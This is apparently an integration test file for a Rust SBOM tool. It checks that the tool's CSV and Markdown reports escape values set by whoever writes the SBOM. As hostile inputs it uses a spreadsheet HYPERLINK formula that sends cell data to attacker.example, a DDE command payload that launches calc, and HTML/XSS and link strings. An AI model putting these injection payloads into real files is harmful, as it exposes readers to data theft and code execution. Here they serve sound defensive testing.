//! Text from an SBOM stays inside the cell it is written into.
//!
//! The CSV and Markdown reports of `view` escaped component names, versions
//! and licences, and wrote a few other values as they came: the component
//! type, the crypto asset type and primitive, the names of weak algorithms
//! and the document's spec version. Each of those is text the SBOM's author
//! chooses, so a crafted SBOM could add spreadsheet formulas to a CSV, and
//! HTML, links and extra table cells to a Markdown report.

use std::process::{Command, Output};

/// What a hostile value carries: a spreadsheet formula, HTML, a link, and
/// the characters that end a CSV field or a Markdown table cell.
const HOSTILE_CSV: &str = r#"x\",\"=HYPERLINK(\\\"http://attacker.example/?\\\"&A1)\",\""#;

fn sbom_tools() -> Command {
    let mut command = Command::new(env!("CARGO_BIN_EXE_sbom-tools"));
    command.args(["--no-color", "--no-config"]);
    command.env("RUST_LOG", "error");
    command
}

fn stdout(output: &Output) -> String {
    assert_eq!(
        output.status.code(),
        Some(0),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8(output.stdout.clone()).expect("UTF-8")
}

fn view(sbom: &str, name: &str, format: &str) -> String {
    let dir = tempfile::tempdir().expect("temp dir");
    let path = dir.path().join(name);
    std::fs::write(&path, sbom).expect("write the SBOM");
    stdout(
        &sbom_tools()
            .arg("view")
            .arg(&path)
            .args(["-o", format])
            .output()
            .expect("view runs"),
    )
}

/// Read CSV the way RFC 4180 says: a quoted field ends at a quote that is
/// not doubled, and what follows it must be a comma or the end of the line.
fn parse_csv_line(line: &str) -> Result<Vec<String>, String> {
    let mut fields = Vec::new();
    let mut chars = line.chars().peekable();
    loop {
        let mut field = String::new();
        if chars.peek() == Some(&'"') {
            chars.next();
            loop {
                match chars.next() {
                    Some('"') if chars.peek() == Some(&'"') => {
                        chars.next();
                        field.push('"');
                    }
                    Some('"') => break,
                    Some(c) => field.push(c),
                    None => return Err(format!("a quoted field does not end: {line}")),
                }
            }
            match chars.peek() {
                None | Some(',') => {}
                Some(c) => return Err(format!("`{c}` follows a closing quote: {line}")),
            }
        } else {
            while let Some(c) = chars.peek() {
                if *c == ',' {
                    break;
                }
                if *c == '"' {
                    return Err(format!("a quote inside an unquoted field: {line}"));
                }
                field.push(*c);
                chars.next();
            }
        }
        fields.push(field);
        match chars.next() {
            Some(',') => {}
            None => return Ok(fields),
            Some(c) => return Err(format!("unexpected `{c}`: {line}")),
        }
    }
}

fn csv_rows(report: &str) -> Vec<Vec<String>> {
    report
        .lines()
        .filter(|line| !line.is_empty())
        .map(|line| parse_csv_line(line).unwrap_or_else(|e| panic!("not CSV: {e}")))
        .collect()
}

/// A spreadsheet runs a cell that starts with one of these as a formula.
fn is_formula(cell: &str) -> bool {
    cell.starts_with(['=', '+', '-', '@', '\t', '\r']) && cell != "-"
}

#[test]
fn a_component_type_stays_in_its_csv_cell() {
    let sbom = format!(
        r#"{{
  "bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1,
  "components": [
    {{"type": "{HOSTILE_CSV}", "bom-ref": "a", "name": "alpha", "version": "1.0.0",
      "purl": "pkg:cargo/alpha@1.0.0"}}
  ]
}}"#
    );
    let report = view(&sbom, "type.cdx.json", "csv");
    let rows = csv_rows(&report);

    let header = &rows[0];
    let row = &rows[1];
    assert_eq!(row.len(), header.len(), "{report}");
    let type_column = header.iter().position(|h| h == "Type").expect("Type");
    assert!(row[type_column].contains("HYPERLINK"), "{row:?}");
    assert!(!row.iter().any(|cell| is_formula(cell)), "{row:?}");
}

/// Not only a hostile value: every SPDX package with a purpose of `FILE`,
/// `SOURCE` or `ARCHIVE` has a type outside the fixed list, and its row was
/// not valid CSV.
#[test]
fn a_type_outside_the_fixed_list_is_valid_csv() {
    let sbom = r#"{
  "spdxVersion": "SPDX-2.3", "dataLicense": "CC0-1.0", "SPDXID": "SPDXRef-DOCUMENT",
  "name": "doc", "documentNamespace": "https://example.com/doc",
  "creationInfo": {"created": "2026-01-01T00:00:00Z", "creators": ["Tool: t"]},
  "packages": [
    {"SPDXID": "SPDXRef-a", "name": "a.tar.gz", "versionInfo": "1.0",
     "downloadLocation": "NOASSERTION", "primaryPackagePurpose": "ARCHIVE"}
  ]
}"#;
    let report = view(sbom, "archive.spdx.json", "csv");
    let rows = csv_rows(&report);

    assert_eq!(rows[1].len(), rows[0].len(), "{report}");
    let type_column = rows[0].iter().position(|h| h == "Type").expect("Type");
    assert!(rows[1][type_column].contains("archive"), "{:?}", rows[1]);
}

#[test]
fn a_crypto_asset_type_stays_in_its_csv_cell() {
    let sbom = r#"{
  "bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1,
  "components": [
    {"type": "cryptographic-asset", "bom-ref": "c", "name": "beta",
     "cryptoProperties": {"assetType": "y\",\"=cmd|' /C calc'!A0\",\""}}
  ]
}"#;
    let report = view(sbom, "crypto.cdx.json", "csv");
    let rows = csv_rows(&report);

    let header = &rows[0];
    let row = &rows[1];
    assert_eq!(row.len(), header.len(), "{report}");
    let column = header
        .iter()
        .position(|h| h == "Crypto Asset Type")
        .expect("Crypto Asset Type");
    assert!(row[column].contains("calc"), "{row:?}");
    assert!(!row.iter().any(|cell| is_formula(cell)), "{row:?}");
}

/// The characters of `text` that Markdown would act on: a `|`, `<`, `[` or
/// backquote with no backslash in front of it.
fn live_markdown(text: &str) -> Vec<char> {
    let mut live = Vec::new();
    let mut escaped = false;
    for c in text.chars() {
        if escaped {
            escaped = false;
        } else if c == '\\' {
            escaped = true;
        } else if matches!(c, '|' | '<' | '[' | '`') {
            live.push(c);
        }
    }
    live
}

const HOSTILE_MARKDOWN: &str = "x | <b>bold</b> | [a](http://attacker.example)";

#[test]
fn crypto_values_stay_in_their_markdown_cells() {
    let sbom = format!(
        r#"{{
  "bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1,
  "components": [
    {{"type": "cryptographic-asset", "bom-ref": "c2", "name": "beta",
      "cryptoProperties": {{"assetType": "{HOSTILE_MARKDOWN}"}}}},
    {{"type": "cryptographic-asset", "bom-ref": "c3", "name": "gamma",
      "cryptoProperties": {{"assetType": "algorithm",
        "algorithmProperties": {{"primitive": "{HOSTILE_MARKDOWN}"}}}}}}
  ]
}}"#
    );
    let report = view(&sbom, "crypto.cdx.json", "markdown");

    let inventory: Vec<&str> = report
        .lines()
        .skip_while(|line| !line.contains("## Cryptographic Inventory"))
        .filter(|line| line.starts_with("| beta") || line.starts_with("| gamma"))
        .collect();
    assert_eq!(inventory.len(), 2, "{report}");
    for row in inventory {
        // Six cells: seven cell borders, and nothing else Markdown acts on.
        assert_eq!(live_markdown(row), ['|'; 7], "{row}");
        assert!(row.contains("attacker.example"), "the value is kept: {row}");
    }
}

#[test]
fn a_weak_algorithm_name_is_escaped_in_markdown() {
    let sbom = r#"{
  "bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1,
  "components": [
    {"type": "cryptographic-asset", "bom-ref": "c1",
     "name": "MD5 <img src=x onerror=alert(1)> [click](http://attacker.example)",
     "cryptoProperties": {"assetType": "algorithm",
       "algorithmProperties": {"primitive": "hash", "algorithmFamily": "MD5"}}}
  ]
}"#;
    let report = view(sbom, "weak.cdx.json", "markdown");

    let line = report
        .lines()
        .find(|line| line.starts_with("**Weak Algorithms:**"))
        .unwrap_or_else(|| panic!("no weak-algorithm line: {report}"));
    assert!(line.contains("MD5"), "{line}");
    assert!(live_markdown(line).is_empty(), "{line}");
}

#[test]
fn a_spec_version_is_escaped_in_markdown() {
    let hostile = "<img src=x> [x](http://attacker.example)";
    let cyclonedx = format!(
        r#"{{"bomFormat": "CycloneDX", "specVersion": "1.6 {hostile}", "version": 1,
  "components": [{{"type": "library", "bom-ref": "a", "name": "alpha", "version": "1.0.0"}}]}}"#
    );
    let spdx = format!(
        r#"{{"spdxVersion": "SPDX-2.3 {hostile}", "dataLicense": "CC0-1.0",
  "SPDXID": "SPDXRef-DOCUMENT", "name": "doc",
  "documentNamespace": "https://example.com/doc",
  "creationInfo": {{"created": "2026-01-01T00:00:00Z", "creators": ["Tool: t"]}},
  "packages": [{{"SPDXID": "SPDXRef-a", "name": "a", "versionInfo": "1.0",
    "downloadLocation": "NOASSERTION"}}]}}"#
    );

    for (sbom, name) in [(cyclonedx, "v.cdx.json"), (spdx, "v.spdx.json")] {
        let report = view(&sbom, name, "markdown");
        let line = report
            .lines()
            .find(|line| line.starts_with("**Version:**"))
            .unwrap_or_else(|| panic!("no version line: {report}"));
        assert!(line.contains("attacker.example"), "{name}: {line}");
        assert!(live_markdown(line).is_empty(), "{name}: {line}");
    }
}
